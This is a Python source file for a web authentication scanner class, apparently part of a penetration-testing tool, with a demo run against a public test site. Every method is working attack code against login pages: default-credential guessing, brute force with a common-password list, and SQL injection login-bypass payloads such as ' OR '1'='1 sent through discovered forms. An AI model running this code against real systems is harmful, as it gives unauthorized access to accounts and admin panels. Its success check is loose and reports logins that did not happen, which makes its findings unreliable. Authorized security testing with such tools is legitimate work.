# src/auth_scanner.py
import requests
from urllib.parse import urljoin
import re

class AuthScanner:
    def __init__(self, base_url, session, username=None, password=None):
        self.base_url = base_url
        self.session = session
        self.username = username
        self.password = password
        self.authenticated = False
        
        # Common login endpoints and default credentials
        self.login_endpoints = [
            '/login', '/admin/login', '/wp-login.php', '/administrator/index.php',
            '/user/login', '/auth/login', '/signin', '/admin', '/admin.php',
            '/cpanel', '/webmail', '/phpmyadmin'
        ]
        
        self.default_credentials = [
            ('admin', 'admin'),
            ('admin', 'password'),
            ('admin', '123456'),
            ('root', 'root'),
            ('root', 'toor'),
            ('test', 'test'),
            ('guest', 'guest'),
            ('user', 'user')
        ]
    
    def detect_login_forms(self):
        """Detect login forms on the target"""
        print("[Auth] Detecting login forms...")
        login_forms = []
        
        try:
            response = self.session.get(self.base_url)
            forms = re.findall(r'<form[^>]*>.*?</form>', response.text, re.DOTALL)
            
            for form in forms:
                if any(keyword in form.lower() for keyword in ['password', 'login', 'signin', 'auth']):
                    # Extract form action and method
                    action_match = re.search(r'action=[\'"]([^\'"]*)[\'"]', form)
                    method_match = re.search(r'method=[\'"]([^\'"]*)[\'"]', form, re.IGNORECASE)
                    
                    action = action_match.group(1) if action_match else ''
                    method = method_match.group(1).upper() if method_match else 'POST'
                    
                    # Extract input fields
                    inputs = re.findall(r'<input[^>]*>', form)
                    input_names = []
                    for input_tag in inputs:
                        name_match = re.search(r'name=[\'"]([^\'"]*)[\'"]', input_tag)
                        if name_match:
                            input_names.append(name_match.group(1))
                    
                    login_forms.append({
                        'action': action,
                        'method': method,
                        'inputs': input_names,
                        'html': form[:500] + '...' if len(form) > 500 else form
                    })
                    
        except Exception as e:
            print(f"[-] Login form detection failed: {e}")
        
        return login_forms
    
    def try_default_credentials(self, login_url, username_field='username', password_field='password'):
        """Try default credentials on a login form"""
        print(f"[Auth] Trying default credentials on {login_url}")
        
        for username, password in self.default_credentials:
            try:
                data = {
                    username_field: username,
                    password_field: password
                }
                
                response = self.session.post(login_url, data=data, allow_redirects=False)
                
                # Check for successful login indicators
                if self.is_login_successful(response, login_url):
                    print(f"[!] Default credentials work: {username}:{password}")
                    return {
                        'type': 'Default Credentials',
                        'severity': 'High',
                        'description': f'Default credentials work: {username}:{password}',
                        'evidence': f'Login URL: {login_url} | Credentials: {username}:{password}',
                        'credentials': {'username': username, 'password': password},
                        'login_url': login_url
                    }
                    
            except Exception as e:
                continue
        
        return None
    
    def is_login_successful(self, response, original_url):
        """Determine if login was successful"""
        # Check for common success indicators
        success_indicators = [
            'logout', 'dashboard', 'welcome', 'admin panel',
            'successful', 'logged in', 'my account'
        ]
        
        failure_indicators = [
            'invalid', 'error', 'incorrect', 'failed', 'wrong'
        ]
        
        response_text = response.text.lower()
        
        # If redirected to different page, might be success
        if response.status_code in [301, 302]:
            location = response.headers.get('Location', '')
            if original_url not in location and 'login' not in location.lower():
                return True
        
        # Check content for success indicators
        if any(indicator in response_text for indicator in success_indicators):
            return True
        
        if not any(indicator in response_text for indicator in failure_indicators):
            # If no failure indicators and response is different, might be success
            return True
        
        return False
    
    def brute_force_login(self, login_url, username_field='username', password_field='password'):
        """Basic brute force with common passwords"""
        print(f"[Auth] Basic brute force on {login_url}")
        
        common_passwords = [
            'password', '123456', 'password123', 'admin', '12345678',
            'qwerty', '123456789', '12345', '1234', '111111',
            '1234567', 'dragon', '123123', 'baseball', 'abc123'
        ]
        
        if self.username:
            for password in common_passwords:
                try:
                    data = {
                        username_field: self.username,
                        password_field: password
                    }
                    
                    response = self.session.post(login_url, data=data, allow_redirects=False)
                    
                    if self.is_login_successful(response, login_url):
                        print(f"[!] Password found: {self.username}:{password}")
                        return {
                            'type': 'Brute Force Success',
                            'severity': 'High',
                            'description': f'Password found via brute force: {password}',
                            'evidence': f'Login URL: {login_url} | Credentials: {self.username}:{password}',
                            'credentials': {'username': self.username, 'password': password},
                            'login_url': login_url
                        }
                        
                except Exception as e:
                    continue
        
        return None
    
    def authenticate(self):
        """Main authentication method"""
        if not self.username or not self.password:
            print("[Auth] No credentials provided, attempting default logins...")
            return self.auto_discover_and_login()
        
        print(f"[Auth] Attempting authentication with {self.username}:{self.password}")
        
        # Try common login endpoints
        for endpoint in self.login_endpoints:
            login_url = urljoin(self.base_url, endpoint)
            try:
                response = self.session.get(login_url)
                if response.status_code == 200:
                    # Try to login
                    login_result = self.try_login(login_url, self.username, self.password)
                    if login_result:
                        self.authenticated = True
                        return login_result
            except:
                continue
        
        return None
    
    def auto_discover_and_login(self):
        """Automatically discover and attempt to login"""
        findings = []
        
        # Detect login forms on main page
        login_forms = self.detect_login_forms()
        
        for form in login_forms:
            action_url = urljoin(self.base_url, form['action']) if form['action'] else self.base_url
            
            # Try default credentials
            default_result = self.try_default_credentials(action_url)
            if default_result:
                findings.append(default_result)
                self.authenticated = True
            
            # Try basic SQL injection on login
            sqli_payloads = ["' OR '1'='1", "admin'--", "' OR 1=1--"]
            for payload in sqli_payloads:
                try:
                    data = {}
                    for input_name in form['inputs']:
                        if any(keyword in input_name.lower() for keyword in ['user', 'name', 'email']):
                            data[input_name] = payload
                        elif 'pass' in input_name.lower():
                            data[input_name] = 'anything'
                        else:
                            data[input_name] = 'test'
                    
                    response = self.session.post(action_url, data=data, allow_redirects=False)
                    
                    if self.is_login_successful(response, action_url):
                        sqli_finding = {
                            'type': 'SQL Injection - Login Bypass',
                            'severity': 'Critical',
                            'description': f'Login bypass via SQLi: {payload}',
                            'evidence': f'Login URL: {action_url} | Payload: {payload}',
                            'login_url': action_url
                        }
                        findings.append(sqli_finding)
                        print(f"[!] Login bypass via SQLi: {payload}")
                        break
                        
                except Exception as e:
                    continue
        
        return findings if findings else None
    
    def try_login(self, login_url, username, password):
        """Attempt login with provided credentials"""
        try:
            # First, get the login page to analyze form
            response = self.session.get(login_url)
            
            # Simple form detection
            if 'name="username"' in response.text or 'name="user"' in response.text:
                username_field = 'username'
            elif 'name="email"' in response.text:
                username_field = 'email'
            else:
                username_field = 'username'  # Default guess
            
            if 'name="password"' in response.text:
                password_field = 'password'
            else:
                password_field = 'pass'  # Default guess
            
            data = {
                username_field: username,
                password_field: password
            }
            
            response = self.session.post(login_url, data=data, allow_redirects=False)
            
            if self.is_login_successful(response, login_url):
                print(f"[!] Authentication successful: {username}:{password}")
                return {
                    'type': 'Authentication Success',
                    'severity': 'Informational',
                    'description': f'Successfully authenticated as {username}',
                    'evidence': f'Login URL: {login_url}',
                    'credentials': {'username': username, 'password': password},
                    'login_url': login_url
                }
                
        except Exception as e:
            print(f"[-] Login attempt failed: {e}")
        
        return None

if __name__ == "__main__":
    import requests
    scanner = AuthScanner("http://testphp.vulnweb.com", requests.Session(), "test", "test")
    results = scanner.authenticate()
    if results:
        print("Authentication findings:", results)